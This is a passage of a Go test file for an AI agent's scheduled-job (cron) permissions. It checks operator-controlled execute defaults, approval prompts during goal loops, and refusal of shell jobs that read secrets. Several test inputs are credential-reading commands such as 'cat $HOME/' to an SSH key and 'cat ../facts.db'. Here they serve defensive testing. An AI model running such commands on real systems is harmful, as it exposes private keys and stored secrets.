	check("run commands", "")
	l.set("", "fleet", "web1")
	check("a machine", "web1")
	l.set("", "fleet", "group:lab")
	check("a group", "db1, group lab")
	l.set("", "agent.host", "deny")
	want.Host = modeDeny
	check("host again", "db1, group lab")
}

func TestAgentMadeJobsCarryTheirOwnValues(t *testing.T) {
	l := newCronSetLab(t)
	gate := &execGate{}
	gate.set(true)
	l.m.execGate = gate
	l.set("", "agent.host", "allow")
	l.set("", "agent.host-exec", "allow")
	never := func(_ context.Context, action, _ string) bool {
		t.Errorf("%s was asked about", action)
		return false
	}
	var asked []string
	host := approval.NewBroker(nil, categorize)
	host.SetAsk(func(_ context.Context, r control.ApprovalRequest) control.ApprovalDecision {
		asked = append(asked, r.Detail)
		return control.DenyOnce
	})
	d := cronp.NewDispatcher(l.m, newCronGate(host, never, l.m))
	call := func(name, args string) (string, bool) {
		t.Helper()
		out, isErr, err := d.Dispatch(operatorCtx(), model.ToolCall{Name: name, Arguments: json.RawMessage(args)})
		if err != nil {
			t.Fatal(err)
		}
		return out, isErr
	}
	if out, isErr := call("cron_add", `{"spec":"@daily","prompt":"summarize","name":"off"}`); isErr {
		t.Fatal(out)
	}
	if out, isErr := call("cron_add", `{"spec":"@daily","prompt":"tidy up","name":"on","exec":true}`); !isErr || out != cronRefusedExec {
		t.Fatalf("execute over the default: %q", out)
	}
	l.set("", "execute", "on")
	if out, isErr := call("cron_add", `{"spec":"@daily","prompt":"tidy up","name":"on","exec":true}`); isErr {
		t.Fatal(out)
	}
	for _, when := range []string{"on", "off"} {
		l.set("", "execute", when)
		for _, j := range l.file().Jobs {
			if j.UseDefault != nil || j.Permissions != nil {
				t.Errorf("job %s carries %v %v", j.Name, j.UseDefault, j.Permissions)
			}
		}
		for _, j := range l.m.ListJobs() {
			if j.Exec != (j.Name == "on") {
				t.Errorf("with the default execute %s, job %s has execute %v", when, j.Name, j.Exec)
			}
		}
	}
	if len(asked) != 0 {
		t.Errorf("asked: %q", asked)
	}
	l.set("", "execute", "on")
	cronInLoop(tuiCron{l.m}, func() bool { return true })
	if out, isErr := call("cron_add", `{"spec":"@daily","prompt":"tidy up","exec":true}`); !isErr || !strings.HasPrefix(out, "not done: the operator did not approve it") || len(l.m.ListJobs()) != 2 ||
		len(asked) != 1 || !strings.HasPrefix(asked[0], cronLoopNote) {
		t.Errorf("while a goal loop runs, the operator says no: %q, asked %q", out, asked)
	}
}

func TestCronInLoopReachesTheManager(t *testing.T) {
	m := &cronManager{}
	if m.looping() {
		t.Error("a manager nobody told about a loop says one runs")
	}
	active := true
	cronInLoop(tuiCron{m}, func() bool { return active })
	if !m.looping() {
		t.Error("the running loop is not seen")
	}
	if active = false; m.looping() {
		t.Error("the loop that ended is still seen")
	}
	cronInLoop(nil, func() bool { return true })
}

func TestCronAdd_AShellJobThatNamesASecretIsRefused(t *testing.T) {
	home, sshKey, _ := fakeHome(t)
	c := &commonFlags{agent: "main", cfgDir: t.TempDir(), dataDir: t.TempDir(), lc: &launchConfig{}}
	for _, p := range []string{launchConfigPath(c.cfgDir), filepath.Join(c.dataDir, "facts.db")} {
		if err := os.WriteFile(p, []byte("s3cret"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	l := newCronSetLab(t)
	gate := &execGate{}
	gate.set(true)
	l.m.execGate = gate
	l.m.named = cronSecretNames(c, &pluginFlags{})
	l.set("", "execute", "on")
	asked := 0
	host := approval.NewBroker(nil, categorize)
	host.SetAsk(func(context.Context, control.ApprovalRequest) control.ApprovalDecision {
		asked++
		return control.ApproveOnce
	})
	d := cronp.NewDispatcher(l.m, newCronGate(host, func(context.Context, string, string) bool { asked++; return true }, l.m))
	call := func(tool string, args map[string]any) (string, bool) {
		t.Helper()
		raw, err := json.Marshal(args)
		if err != nil {
			t.Fatal(err)
		}
		out, isErr, err := d.Dispatch(operatorCtx(), model.ToolCall{Name: tool, Arguments: raw})
		if err != nil {
			t.Fatal(err)
		}
		return out, isErr
	}
	reads := map[string]string{
		"the config file":                    printFile(launchConfigPath(c.cfgDir)),
		"a key under the home folder":        printFile(sshKey),
		"a database, from the job's folder":  "cat ../facts.db",
		"a key, by a name with the variable": "cat $HOME/" + filepath.ToSlash(strings.TrimPrefix(sshKey, home+string(filepath.Separator))),
	}
	for _, cell := range []string{"allow", "ask"} {
		l.set("", "agent.host_exec", cell)
		for what, command := range reads {
			out, isErr := call("cron_add", map[string]any{"spec": "@daily", "kind": "shell", "prompt": command})
			if !isErr || !strings.Contains(out, "holds secrets") || !strings.Contains(out, "this command names it") {
				t.Errorf("%s, %s: isErr=%v %q", cell, what, isErr, out)
			}
		}
	}
	if n := len(l.m.ListJobs()); n != 0 || asked != 0 {
		t.Fatalf("%d jobs made, %d questions asked", n, asked)
	}
	l.set("", "agent.host_exec", "allow")
	if out, isErr := call("cron_add", map[string]any{"spec": "@daily", "kind": "shell", "prompt": "echo hi"}); isErr {
		t.Fatal(out)
	}
	jobs := l.m.ListJobs()
	if len(jobs) != 1 || jobs[0].Prompt != "echo hi" {
		t.Fatalf("an ordinary command: %+v", jobs)
	}
	out, isErr := call("cron_edit", map[string]any{"id": jobs[0].ID, "prompt": reads["the config file"]})
	if now := l.m.ListJobs()[0]; !isErr || !strings.Contains(out, "holds secrets") || now.Prompt != "echo hi" || asked != 0 {
		t.Errorf("the edit: isErr=%v %q, the job runs %q, asked %d", isErr, out, now.Prompt, asked)
	}
}
